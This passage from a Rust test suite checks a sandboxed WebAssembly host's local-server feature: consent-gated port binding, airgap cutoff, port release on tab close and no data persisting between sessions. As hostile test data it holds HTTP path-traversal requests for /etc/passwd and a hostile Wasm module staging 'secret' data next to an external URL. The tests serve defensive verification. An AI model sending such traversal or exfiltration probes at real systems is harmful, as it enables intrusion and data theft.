    }
    // Memoria:
    //   0..: host_str
    //   64..: buffer de recepción
    //   256..: respuesta "PONG:" + payload
    //   512: i64 listener_id
    //   520: i64 conn_id
    //   528: i32 listen_code (si < 0, error)
    //   532: i32 recv_len
    //   536: i32 send_res
    //   540: i32 done
    //   544: i32 close_res
    let src = format!(
        r#"(module
          (import "wasos_v1" "io_submit" (func $io_submit (param i32 i32) (result i32)))
          (import "wasos_v1" "io_poll" (func $io_poll (param i32 i32) (result i32)))
          (import "wasos_v1" "handle_close" (func $local_close_conn (param i64) (result i32)))
          (memory (export "memory") 1)
          (data (i32.const 0) "{escaped}")
          (data (i32.const 256) "PONG:")
          (global $next_req (mut i64) (i64.const 1))
          (func $local_listen (param $hp i32) (param $hl i32) (param $port i32) (result i64)
            (local $req i64)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 80))
            (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $port)))
            (i32.store (i32.const 8240) (local.get $hp))
            (i32.store (i32.const 8244) (local.get $hl))
            (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
            (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
            (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264))))))
            (i64.load (i32.const 8272))
          )
          (func $local_accept (param $lid i64) (result i64)
            (local $req i64)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 81))
            (i64.store (i32.const 8208) (local.get $lid))
            (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
            (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
            (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264))))))
            (i64.load (i32.const 8272))
          )
          (func $local_recv (param $cid i64) (param $op i32) (param $oc i32) (result i32)
            (local $req i64)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 82))
            (i64.store (i32.const 8208) (local.get $cid))
            (i32.store (i32.const 8248) (local.get $op))
            (i32.store (i32.const 8252) (local.get $oc))
            (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i32.const -1))))
            (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i32.const -5))))
            (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i32.load (i32.const 8264)))))
            (i32.wrap_i64 (i64.load (i32.const 8272)))
          )
          (func $local_send (param $cid i64) (param $ptr i32) (param $len i32) (result i32)
            (local $req i64)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 83))
            (i64.store (i32.const 8208) (local.get $cid))
            (i32.store (i32.const 8240) (local.get $ptr))
            (i32.store (i32.const 8244) (local.get $len))
            (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i32.const -1))))
            (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i32.const -5))))
            (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i32.load (i32.const 8264)))))
            (i32.wrap_i64 (i64.load (i32.const 8272)))
          )
          (func (export "wasos_init") (param i32 i32))
          (func (export "wasos_frame") (param i32)
            (local $lid i64)
            (local $cid i64)
            (local $n i32)
            ;; Si ya terminamos, no hacer nada.
            (if (i32.load (i32.const 540)) (then (return)))
            ;; 1. Intentar bind si aún no tenemos listener.
            (local.set $lid (i64.load (i32.const 512)))
            (if (i64.le_s (local.get $lid) (i64.const 0))
              (then
                (local.set $lid (call $local_listen (i32.const 0) (i32.const {hlen}) (i32.const {port})))
                (i64.store (i32.const 512) (local.get $lid))
                (i32.store (i32.const 528) (i32.wrap_i64 (local.get $lid)))
                (if (i64.le_s (local.get $lid) (i64.const 0))
                  (then (return)))
              )
            )
            ;; 2. Aceptar conexión si aún no tenemos conn.
            (local.set $cid (i64.load (i32.const 520)))
            (if (i64.le_s (local.get $cid) (i64.const 0))
              (then
                (local.set $cid (call $local_accept (local.get $lid)))
                (if (i64.le_s (local.get $cid) (i64.const 0))
                  (then (return)))
                (i64.store (i32.const 520) (local.get $cid))
              )
            )
            ;; 3. Leer datos del cliente.
            (local.set $n (call $local_recv (local.get $cid) (i32.const 64) (i32.const 128)))
            (i32.store (i32.const 532) (local.get $n))
            (if (i32.gt_s (local.get $n) (i32.const 0))
              (then
                ;; Copiar payload tras "PONG:" en offset 261 y responder.
                (memory.copy (i32.const 261) (i32.const 64) (local.get $n))
                (i32.store (i32.const 536)
                  (call $local_send (local.get $cid) (i32.const 256) (i32.add (i32.const 5) (local.get $n))))
                (i32.store (i32.const 544) (call $local_close_conn (local.get $cid)))
                (i32.store (i32.const 540) (i32.const 1))
              )
            )
          )
          (func (export "get_listen_code") (result i32) (i32.load (i32.const 528)))
        )"#
    );
    wat::parse_str(&src).unwrap()
}

#[cfg(all(feature = "net", feature = "nav", feature = "abi"))]
fn local_server_probe_wasm(host_str: &str, port: u16) -> Vec<u8> {
    let hbytes = host_str.as_bytes();
    let hlen = hbytes.len();
    let mut escaped = String::new();
    for &b in hbytes {
        escaped.push_str(&format!("\\{b:02x}"));
    }
    let src = format!(
        r#"(module
          (import "wasos_v1" "io_submit" (func $io_submit (param i32 i32) (result i32)))
          (import "wasos_v1" "io_poll" (func $io_poll (param i32 i32) (result i32)))
          (import "wasos_v1" "log" (func $log (param i32 i32) (result i32)))
          (memory (export "memory") 1)
          (data (i32.const 0) "{escaped}")
          (global $next_req (mut i64) (i64.const 1))
          (func $local_listen (param $hp i32) (param $hl i32) (param $port i32) (result i64)
            (local $req i64)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 80))
            (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $port)))
            (i32.store (i32.const 8240) (local.get $hp))
            (i32.store (i32.const 8244) (local.get $hl))
            (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
            (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
            (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264))))))
            (i64.load (i32.const 8272))
          )
          (func (export "wasos_init") (param i32 i32))
          (func (export "wasos_frame") (param i32)
            (local $rc i64)
            (local.set $rc (call $local_listen (i32.const 0) (i32.const {hlen}) (i32.const {port})))
            (i64.store (i32.const 128) (local.get $rc))
            ;; Codificamos `1 + 64` si rc > 0 o `rc + 64` en un único byte ASCII válido para `log`.
            (i32.store8 (i32.const 140)
              (i32.add (select (i32.const 1) (i32.wrap_i64 (local.get $rc)) (i64.gt_s (local.get $rc) (i64.const 0))) (i32.const 64)))
            (drop (call $log (i32.const 140) (i32.const 1)))
          )
        )"#
    );
    wat::parse_str(&src).unwrap()
}

#[cfg(all(feature = "net", feature = "nav", feature = "abi"))]
#[test]
fn local_port_loopback_roundtrip() {
    use std::io::{Read, Write};
    use std::net::{TcpListener, TcpStream};
    use std::time::{Duration, Instant};
    use wasos_protocol::{LocalServerStats, VerifiedOrigin};

    let port = free_loopback_port();
    let host = wasos_app::Host::default();
    host.install_shell().unwrap();
    host.install_nav().unwrap();
    host.install_net().unwrap();
    host.install_surface().unwrap();
    host.install_abi_process().unwrap();

    let origin = VerifiedOrigin::https("dev.example", None).unwrap();
    let tab = host.open_tab(origin.clone()).unwrap();
    let sid = host.tab_session(tab).unwrap();
    let wasm = local_server_echo_wasm("127.0.0.1", port);
    let inst = host
        .load_local_wasm(sid, origin.clone(), &wasm, 4, 4, None)
        .unwrap()
        .instance;

    #[cfg(target_os = "linux")]
    {
        let child_pid = host
            .abi_child_pid(sid, inst)
            .unwrap()
            .expect("proceso hijo ABI");
        let parent_ns = std::fs::read_link("/proc/self/ns/net").unwrap();
        let child_ns = std::fs::read_link(format!("/proc/{child_pid}/ns/net")).unwrap();
        assert_ne!(
            parent_ns, child_ns,
            "el hijo Wasm debe estar aislado en su propio net namespace (CLONE_NEWNET)"
        );
    }

    // Sin consentimiento, el host no abre el socket y registra la solicitud pendiente.
    let _ = host.step_abi_app(sid, inst, 16, 1000, Vec::new()).unwrap();
    assert_eq!(host.take_pending_local_port_request(sid), Some(port));
    assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
    assert!(TcpStream::connect(("127.0.0.1", port)).is_err());

    // Confirmación explícita del usuario en el host.
    host.allow_local_port(sid, port).unwrap();
    let _ = host.step_abi_app(sid, inst, 16, 1016, Vec::new()).unwrap();
    assert_eq!(host.active_local_ports(sid), vec![port]);
    assert_eq!(host.local_server_stats().unwrap().active_listeners, 1);

    // Cliente local real se conecta y envía "PING-WASOS".
    let mut client = TcpStream::connect(("127.0.0.1", port)).unwrap();
    client
        .set_read_timeout(Some(Duration::from_millis(2000)))
        .unwrap();
    client.write_all(b"PING-WASOS").unwrap();
    client.flush().unwrap();

    // Avanzar frames en el host para accept + recv + send + close_conn.
    let deadline = Instant::now() + Duration::from_secs(2);
    let mut now = 1032u64;
    let mut resp = Vec::new();
    while Instant::now() < deadline && resp.is_empty() {
        let _ = host.step_abi_app(sid, inst, 16, now, Vec::new()).unwrap();
        now += 16;
        let _ = client.read_to_end(&mut resp);
        if resp.is_empty() {
            std::thread::sleep(Duration::from_millis(5));
        }
    }
    assert_eq!(resp, b"PONG:PING-WASOS");
    let stats = host.local_server_stats().unwrap();
    assert_eq!(stats.active_conns, 0);
    assert!(stats.total_bytes_rx >= 10);
    assert!(stats.total_bytes_tx >= 15);
    drop(client);

    // Al cerrar la pestaña, el puerto se libera al instante.
    host.close_tab(tab).unwrap();
    assert_eq!(
        host.local_server_stats().unwrap(),
        LocalServerStats {
            active_listeners: 0,
            active_conns: 0,
            total_bytes_rx: stats.total_bytes_rx,
            total_bytes_tx: stats.total_bytes_tx,
        }
    );
    assert!(TcpStream::connect(("127.0.0.1", port)).is_err());
    let rebound = TcpListener::bind(("127.0.0.1", port));
    assert!(
        rebound.is_ok(),
        "el puerto debe quedar liberado al cerrar la pestaña"
    );
}

#[cfg(all(feature = "net", feature = "nav", feature = "abi"))]
#[test]
fn local_port_bind_escape_attack() {
    use std::net::{TcpListener, TcpStream};
    use wasos_protocol::{LocalServerError, VerifiedOrigin};

    let port = free_loopback_port();
    let host = wasos_app::Host::default();
    host.install_shell().unwrap();
    host.install_nav().unwrap();
    host.install_net().unwrap();
    host.install_surface().unwrap();
    host.install_abi_process().unwrap();

    let origin = VerifiedOrigin::https("evil.example", None).unwrap();
    let tab = host.open_tab(origin.clone()).unwrap();
    let sid = host.tab_session(tab).unwrap();

    // 1. Rechaza hosts distintos de 127.0.0.1 y puertos < 1024 sin encolar consentimiento.
    for (bad_host, bad_port) in [
        ("0.0.0.0", port),
        ("::", port),
        ("::1", port),
        ("localhost", port),
        ("192.168.1.1", port),
        ("127.0.0.1", 0),
        ("127.0.0.1", 80),
        ("127.0.0.1", 443),
        ("127.0.0.1", 1023),
    ] {
        let wasm = local_server_probe_wasm(bad_host, bad_port);
        let inst = host
            .load_local_wasm(sid, origin.clone(), &wasm, 4, 4, None)
            .unwrap()
            .instance;
        let rep = host.step_abi_app(sid, inst, 16, 1000, Vec::new()).unwrap();
        let code = (rep.logs[0].as_bytes()[0] as i32) - 64;
        assert_eq!(
            code, -2,
            "debe bloquear ({bad_host}:{bad_port}) con código -2, obtuvo {code}"
        );
        assert_eq!(host.take_pending_local_port_request(sid), None);
        assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
        let _ = host.destroy_abi_app(sid, inst);
    }

    assert_eq!(
        host.allow_local_port(sid, 80),
        Err(LocalServerError::ForbiddenPort)
    );
    assert_eq!(
        host.allow_local_port(sid, 1023),
        Err(LocalServerError::ForbiddenPort)
    );

    // 2. Sin consentimiento, 127.0.0.1:<puerto >= 1024> devuelve -2 (PermissionDenied) y no enlaza.
    let probe_ok = local_server_probe_wasm("127.0.0.1", port);
    let inst = host
        .load_local_wasm(sid, origin.clone(), &probe_ok, 4, 4, None)
        .unwrap()
        .instance;
    let rep = host.step_abi_app(sid, inst, 16, 1016, Vec::new()).unwrap();
    assert_eq!((rep.logs[0].as_bytes()[0] as i32) - 64, -2);
    assert_eq!(host.take_pending_local_port_request(sid), Some(port));
    assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
    assert!(TcpStream::connect(("127.0.0.1", port)).is_err());

    // 3. Con listener activo, activar AIR01 corta el socket y bloquea re-apertura.
    host.allow_local_port(sid, port).unwrap();
    let rep = host.step_abi_app(sid, inst, 16, 1032, Vec::new()).unwrap();
    assert!(
        ((rep.logs[0].as_bytes()[0] as i32) - 64) > 0,
        "debe enlazar tras consentimiento"
    );
    assert_eq!(host.local_server_stats().unwrap().active_listeners, 1);

    assert!(host.set_session_airgap(sid, true));
    assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
    assert!(TcpStream::connect(("127.0.0.1", port)).is_err());
    assert_eq!(
        host.allow_local_port(sid, port),
        Err(LocalServerError::AirgapBlocked)
    );
    let rep = host.step_abi_app(sid, inst, 16, 1048, Vec::new()).unwrap();
    assert_eq!((rep.logs[0].as_bytes()[0] as i32) - 64, -2);

    // Fail-closed: desactivar AIR01 no restaura el consentimiento previo.
    assert!(!host.set_session_airgap(sid, false));
    let rep = host.step_abi_app(sid, inst, 16, 1064, Vec::new()).unwrap();
    assert_eq!((rep.logs[0].as_bytes()[0] as i32) - 64, -2);
    assert_eq!(host.take_pending_local_port_request(sid), Some(port));

    // 4. Navegar cierra el listener y libera el puerto al instante.
    host.allow_local_port(sid, port).unwrap();
    let rep = host.step_abi_app(sid, inst, 16, 1080, Vec::new()).unwrap();
    assert!(((rep.logs[0].as_bytes()[0] as i32) - 64) > 0);
    assert_eq!(host.local_server_stats().unwrap().active_listeners, 1);

    let next_origin = VerifiedOrigin::https("other.example", None).unwrap();
    let route = wasos_protocol::AppRoute::parse("/").unwrap();
    host.host_navigate(sid, next_origin, route).unwrap();
    assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
    assert!(TcpStream::connect(("127.0.0.1", port)).is_err());
    let rebound = TcpListener::bind(("127.0.0.1", port));
    assert!(rebound.is_ok(), "el puerto debe liberarse al navegar");
    drop(rebound);

    host.close_tab(tab).unwrap();
}

#[cfg(all(
    feature = "net",
    feature = "nav",
    feature = "abi",
    feature = "storage",
    feature = "fs",
    feature = "https"
))]
fn dev01_temp_dir(tag: &str) -> std::path::PathBuf {
    use std::sync::atomic::{AtomicU64, Ordering};
    static COUNTER: AtomicU64 = AtomicU64::new(0);
    let n = COUNTER.fetch_add(1, Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!("wasos-dev01-{tag}-{}-{n}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

#[cfg(all(
    feature = "net",
    feature = "nav",
    feature = "abi",
    feature = "storage",
    feature = "fs",
    feature = "https"
))]
fn dev01_http_exchange(
    host: &wasos_app::Host,
    sid: wasos_protocol::SessionId,
    inst: wasos_protocol::AbiInstanceId,
    port: u16,
    req_bytes: &[u8],
    now: &mut u64,
    last_fb: &mut Option<Vec<u8>>,
) -> String {
    use std::io::{Read, Write};
    use std::net::TcpStream;
    use std::time::{Duration, Instant};

    let mut client = TcpStream::connect(("127.0.0.1", port)).unwrap();
    client
        .set_read_timeout(Some(Duration::from_millis(50)))
        .unwrap();
    client.write_all(req_bytes).unwrap();
    client.flush().unwrap();

    let deadline = Instant::now() + Duration::from_secs(3);
    let mut raw = Vec::new();
    let mut chunk = [0u8; 2048];
    while Instant::now() < deadline {
        let rep = host.step_abi_app(sid, inst, 16, *now, Vec::new()).unwrap();
        *now += 16;
        if let Some((_, _, rgba)) = rep.presented {
            *last_fb = Some(rgba);
        }
        match client.read(&mut chunk) {
            Ok(0) => {
                if !raw.is_empty() {
                    break;
                }
            }
            Ok(n) => {
                raw.extend_from_slice(&chunk[..n]);
                if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                    let headers = String::from_utf8_lossy(&raw[..pos]).to_ascii_lowercase();
                    let cl = headers
                        .lines()
                        .find_map(|l| l.strip_prefix("content-length:"))
                        .and_then(|v| v.trim().parse::<usize>().ok())
                        .unwrap_or(0);
                    if raw.len() >= pos + 4 + cl {
                        break;
                    }
                }
            }
            Err(e)
                if e.kind() == std::io::ErrorKind::WouldBlock
                    || e.kind() == std::io::ErrorKind::TimedOut => {}
            Err(e) => panic!("error leyendo respuesta HTTP local: {e}"),
        }
    }
    String::from_utf8(raw).expect("respuesta HTTP UTF-8 válida")
}

#[cfg(all(
    feature = "net",
    feature = "nav",
    feature = "abi",
    feature = "storage",
    feature = "fs",
    feature = "https"
))]
fn dev01_wait_for_port(
    host: &wasos_app::Host,
    sid: wasos_protocol::SessionId,
    inst: wasos_protocol::AbiInstanceId,
    port: u16,
    now: &mut u64,
    last_fb: &mut Option<Vec<u8>>,
) {
    for _ in 0..40 {
        let rep = host.step_abi_app(sid, inst, 16, *now, Vec::new()).unwrap();
        *now += 16;
        if let Some((_, _, rgba)) = rep.presented {
            *last_fb = Some(rgba);
        }
        if host.active_local_ports(sid) == vec![port] {
            return;
        }
    }
    panic!(
        "devserver no enlazó 127.0.0.1:{port}; puertos activos: {:?}",
        host.active_local_ports(sid)
    );
}

#[cfg(all(
    feature = "net",
    feature = "nav",
    feature = "abi",
    feature = "storage",
    feature = "fs",
    feature = "https"
))]
#[test]
fn ephemeral_dev_server_ui() {
    use std::net::{TcpListener, TcpStream};
    use wasos_protocol::{StorageLimits, VerifiedOrigin};

    const PORT: u16 = 7788;
    const DEVSERVER_WASM: &[u8] = include_bytes!("../../../www/devserver.wasm");

    let storage_dir = dev01_temp_dir("ui");
    let host = wasos_app::Host::default();
    host.install_shell().unwrap();
    host.install_nav().unwrap();
    host.install_net().unwrap();
    host.install_surface().unwrap();
    host.install_storage_dir(&storage_dir, StorageLimits::default())
        .unwrap();
    host.install_abi_process().unwrap();

    let origin = VerifiedOrigin::local("devserver.wasm").unwrap();
    let tab = host.open_tab(origin.clone()).unwrap();
    let sid = host.tab_session(tab).unwrap();
    let inst = host
        .load_local_wasm(sid, origin.clone(), DEVSERVER_WASM, 640, 400, None)
        .unwrap()
        .instance;

    #[cfg(target_os = "linux")]
    {
        let child_pid = host
            .abi_child_pid(sid, inst)
            .unwrap()
            .expect("proceso hijo ABI");
        let parent_ns = std::fs::read_link("/proc/self/ns/net").unwrap();
        let child_ns = std::fs::read_link(format!("/proc/{child_pid}/ns/net")).unwrap();
        assert_ne!(
            parent_ns, child_ns,
            "devserver debe correr en su propio net namespace (CLONE_NEWNET)"
        );
    }

    let mut now = 1000u64;
    let mut last_fb: Option<Vec<u8>> = None;

    // 1. Arranque sin consentimiento: solicita 7788 pero no enlaza el socket.
    let rep = host.step_abi_app(sid, inst, 16, now, Vec::new()).unwrap();
    now += 16;
    if let Some((w, h, rgba)) = rep.presented {
        assert_eq!((w, h), (640, 400));
        last_fb = Some(rgba);
    }
    assert_eq!(host.take_pending_local_port_request(sid), Some(PORT));
    assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
    assert!(TcpStream::connect(("127.0.0.1", PORT)).is_err());
    let fb_waiting = last_fb.clone();

    // 2. Confirmación del usuario en la barra confiable: enlaza 127.0.0.1:7788 y actualiza UI.
    host.allow_local_port(sid, PORT).unwrap();
    dev01_wait_for_port(&host, sid, inst, PORT, &mut now, &mut last_fb);
    assert_eq!(host.local_server_stats().unwrap().active_listeners, 1);
    let fb_listening = last_fb.clone().expect("superficie presentada al escuchar");
    if let Some(waiting) = fb_waiting.as_ref() {
        assert_ne!(
            waiting, &fb_listening,
            "la UI debe cambiar de estado al empezar a escuchar"
        );
    }

    // 3. Consultas HTTP reales por 127.0.0.1:7788.
    let health = dev01_http_exchange(
        &host,
        sid,
        inst,
        PORT,
        b"GET /health HTTP/1.1\r\nHost: 127.0.0.1:7788\r\n\r\n",
        &mut now,
        &mut last_fb,
    );
    assert!(health.starts_with("HTTP/1.1 200 OK"), "health: {health}");
    assert!(health.contains("\"service\":\"wasos-devserver\""));
    assert!(health.contains("\"ephemeral\":true"));

    let put_req =
        b"PUT /kv/proyecto HTTP/1.1\r\nHost: 127.0.0.1:7788\r\nContent-Length: 9\r\n\r\nwasos-m36";
    let put_resp = dev01_http_exchange(&host, sid, inst, PORT, put_req, &mut now, &mut last_fb);
    assert!(put_resp.starts_with("HTTP/1.1 200 OK"), "put: {put_resp}");
    assert!(put_resp.contains("\"ok\":true"));

    let get_resp = dev01_http_exchange(
        &host,
        sid,
        inst,
        PORT,
        b"GET /kv/proyecto HTTP/1.1\r\nHost: 127.0.0.1:7788\r\n\r\n",
        &mut now,
        &mut last_fb,
    );
    assert!(get_resp.starts_with("HTTP/1.1 200 OK"), "get: {get_resp}");
    assert!(get_resp.ends_with("wasos-m36"), "get body: {get_resp}");

    // Avanzar frame y confirmar inspección visual actualizada en la misma pestaña.
    let rep = host.step_abi_app(sid, inst, 16, now, Vec::new()).unwrap();
    now += 16;
    if let Some((_, _, rgba)) = rep.presented {
        last_fb = Some(rgba);
    }
    let fb_after_put = last_fb.clone().expect("superficie tras PUT");
    assert_ne!(
        fb_listening, fb_after_put,
        "el inspector visual debe actualizarse al recibir peticiones HTTP"
    );

    let del_resp = dev01_http_exchange(
        &host,
        sid,
        inst,
        PORT,
        b"DELETE /kv/proyecto HTTP/1.1\r\nHost: 127.0.0.1:7788\r\n\r\n",
        &mut now,
        &mut last_fb,
    );
    assert!(del_resp.starts_with("HTTP/1.1 200 OK"), "del: {del_resp}");
    let get_deleted = dev01_http_exchange(
        &host,
        sid,
        inst,
        PORT,
        b"GET /kv/proyecto HTTP/1.1\r\nHost: 127.0.0.1:7788\r\n\r\n",
        &mut now,
        &mut last_fb,
    );
    assert!(
        get_deleted.starts_with("HTTP/1.1 404 Not Found"),
        "get tras delete: {get_deleted}"
    );

    // Guardar una clave temporal antes de cerrar la pestaña.
    let eph_req =
        b"PUT /kv/efimero HTTP/1.1\r\nHost: 127.0.0.1:7788\r\nContent-Length: 8\r\n\r\ntemporal";
    let eph_resp = dev01_http_exchange(&host, sid, inst, PORT, eph_req, &mut now, &mut last_fb);
    assert!(eph_resp.starts_with("HTTP/1.1 200 OK"), "eph: {eph_resp}");

    // 4. Al cerrar la pestaña, el puerto se libera al instante.
    host.close_tab(tab).unwrap();
    let stats = host.local_server_stats().unwrap();
    assert_eq!(stats.active_listeners, 0);
    assert_eq!(stats.active_conns, 0);
    assert!(TcpStream::connect(("127.0.0.1", PORT)).is_err());
    let rebound = TcpListener::bind(("127.0.0.1", PORT));
    assert!(
        rebound.is_ok(),
        "el puerto 7788 debe quedar libre al cerrar"
    );
    drop(rebound);

    // 5. Reabrir la app en una nueva pestaña: cero persistencia de datos previos.
    let tab2 = host.open_tab(origin.clone()).unwrap();
    let sid2 = host.tab_session(tab2).unwrap();
    let inst2 = host
        .load_local_wasm(sid2, origin, DEVSERVER_WASM, 640, 400, None)
        .unwrap()
        .instance;
    host.allow_local_port(sid2, PORT).unwrap();
    dev01_wait_for_port(&host, sid2, inst2, PORT, &mut now, &mut last_fb);
    let gone = dev01_http_exchange(
        &host,
        sid2,
        inst2,
        PORT,
        b"GET /kv/efimero HTTP/1.1\r\nHost: 127.0.0.1:7788\r\n\r\n",
        &mut now,
        &mut last_fb,
    );
    assert!(
        gone.starts_with("HTTP/1.1 404 Not Found"),
        "no debe persistir estado tras cerrar la pestaña: {gone}"
    );
    host.close_tab(tab2).unwrap();

    // Ningún archivo persistido en el directorio de almacenamiento.
    assert_eq!(
        std::fs::read_dir(&storage_dir).unwrap().count(),
        0,
        "devserver no debe crear archivos en disco"
    );
    let _ = std::fs::remove_dir_all(&storage_dir);
}

#[cfg(all(
    feature = "net",
    feature = "nav",
    feature = "abi",
    feature = "storage",
    feature = "fs",
    feature = "https"
))]
#[test]
fn ephemeral_dev_server_isolation_attack() {
    use std::net::TcpStream;
    use wasos_protocol::{LocalServerError, StorageLimits, VerifiedOrigin};

    const PORT: u16 = 7788;
    const DEVSERVER_WASM: &[u8] = include_bytes!("../../../www/devserver.wasm");

    // 1. Auditoría estática del módulo de referencia: cero imports de disco o red externa.
    for forbidden in [
        "fs_pick_open",
        "fs_read",
        "fs_write",
        "storage_get",
        "storage_set",
        "fetch_start",
        "ws_connect",
        "nav_request",
    ] {
        assert!(
            !DEVSERVER_WASM
                .windows(forbidden.len())
                .any(|w| w == forbidden.as_bytes()),
            "devserver.wasm no debe importar ni referenciar {forbidden}"
        );
    }

    // 2. Pruebas en ejecución real contra devserver.wasm (traversal HTTP + AIR01).
    let storage_dir = dev01_temp_dir("iso");
    let host = wasos_app::Host::default();
    host.install_shell().unwrap();
    host.install_nav().unwrap();
    host.install_net().unwrap();
    host.install_https().unwrap();
    host.install_fs().unwrap();
    host.install_surface().unwrap();
    host.install_storage_dir(&storage_dir, StorageLimits::default())
        .unwrap();
    host.install_abi_process().unwrap();

    let origin = VerifiedOrigin::local("devserver.wasm").unwrap();
    let tab = host.open_tab(origin.clone()).unwrap();
    let sid = host.tab_session(tab).unwrap();
    let inst = host
        .load_local_wasm(sid, origin.clone(), DEVSERVER_WASM, 640, 400, None)
        .unwrap()
        .instance;

    let mut now = 2000u64;
    let mut last_fb: Option<Vec<u8>> = None;
    host.allow_local_port(sid, PORT).unwrap();
    dev01_wait_for_port(&host, sid, inst, PORT, &mut now, &mut last_fb);

    for (req, expected_prefixes) in [
        (
            &b"PUT /kv/..%2Fetc%2Fpasswd HTTP/1.1\r\nHost: 127.0.0.1:7788\r\nContent-Length: 1\r\n\r\nx"[..],
            &["HTTP/1.1 400", "HTTP/1.1 404"][..],
        ),
        (
            &b"PUT /kv/../secret HTTP/1.1\r\nHost: 127.0.0.1:7788\r\nContent-Length: 1\r\n\r\nx"[..],
            &["HTTP/1.1 400", "HTTP/1.1 404"][..],
        ),
        (
            &b"GET /etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:7788\r\n\r\n"[..],
            &["HTTP/1.1 404"][..],
        ),
        (
            &b"TRACE / HTTP/1.1\r\nHost: 127.0.0.1:7788\r\n\r\n"[..],
            &["HTTP/1.1 404", "HTTP/1.1 405"][..],
        ),
    ] {
        let resp = dev01_http_exchange(&host, sid, inst, PORT, req, &mut now, &mut last_fb);
        assert!(
            expected_prefixes.iter().any(|p| resp.starts_with(p)),
            "respuesta inesperada para petición hostil: {resp}"
        );
    }

    // Activar AIR01 corta el socket local al instante y bloquea re-apertura.
    assert!(host.set_session_airgap(sid, true));
    assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
    assert!(TcpStream::connect(("127.0.0.1", PORT)).is_err());
    assert_eq!(
        host.allow_local_port(sid, PORT),
        Err(LocalServerError::AirgapBlocked)
    );
    host.close_tab(tab).unwrap();

    // 3. Contención ante un módulo hostil bajo el mismo origen local:devserver.wasm.
    let hostile_wat = r#"(module
      (import "wasos_v1" "io_submit" (func $io_submit (param i32 i32) (result i32)))
      (import "wasos_v1" "io_poll" (func $io_poll (param i32 i32) (result i32)))
      (import "wasos_v1" "log" (func $log (param i32 i32) (result i32)))
      (memory (export "memory") 1)
      (data (i32.const 0) "leak")
      (data (i32.const 8) "secret")
      (data (i32.const 16) "https://1.1.1.1/")
      (data (i32.const 40) "0.0.0.0")
      (global $next_req (mut i64) (i64.const 1))
      (func $storage_set (param $kp i32) (param $kl i32) (param $vp i32) (param $vl i32) (result i32)
        (local $req i64)
        (local.set $req (global.get $next_req))
        (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
        (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
        (i64.store (i32.const 8192) (local.get $req))
        (i32.store16 (i32.const 8200) (i32.const 61))
        (i32.store (i32.const 8240) (local.get $kp))
        (i32.store (i32.const 8244) (local.get $kl))
        (i32.store (i32.const 8248) (local.get $vp))
        (i32.store (i32.const 8252) (local.get $vl))
        (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i32.const -1))))
        (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i32.const -5))))
        (i32.load (i32.const 8264))
      )
      (func $fs_pick_open (param $rights i32) (result i64)
        (local $req i64)
        (local.set $req (global.get $next_req))
        (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
        (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
        (i64.store (i32.const 8192) (local.get $req))
